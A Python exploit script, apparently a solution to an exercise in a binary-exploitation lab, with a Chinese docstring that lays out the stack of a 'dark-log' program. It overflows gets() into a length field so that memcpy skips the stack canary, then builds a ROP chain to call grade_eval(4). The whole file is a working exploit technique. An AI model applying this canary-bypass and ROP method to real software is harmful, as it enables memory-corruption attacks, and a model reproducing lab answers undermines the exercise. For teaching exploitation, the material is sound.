#!/usr/bin/env python3
"""Task 4: 绕过 dark-log 的 Stack Protector，调用 grade_eval(4)。

struct log_frame 的栈布局：
    rbp-0x120 ~ rbp-0xa1 : expression[128]
    rbp-0xa0  ~ rbp-0x21 : logMsg[128]
    rbp-0x20  ~ rbp-0x1d : len
    rbp-0x08  ~ rbp-0x01 : canary
    rbp+0x08             : return address

gets(expression) 可以写穿到 len（距起点 0x100=256 字节），但够不到
canary（距起点 0x118=280 字节）。把 len 改成 0xa8=168 后，
memcpy(logMsg + len, expression, 128) 的目标正好是 rbp+8，
也就是从返回地址开始写，完全跳过 canary。
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)
p32 = lambda x: struct.pack("<I", x)

POP_RDI = 0x4018A3
RET = 0x4018A4
GRADE_EVAL = 0x401677

chain = p64(POP_RDI) + p64(4) + p64(RET) + p64(GRADE_EVAL)

payload = chain + b"A" * (128 - len(chain))   # expression[128]
payload += b"B" * 128                          # logMsg[128]
payload += p32(168)                            # len = 0xa8

sys.stdout.buffer.write(payload)
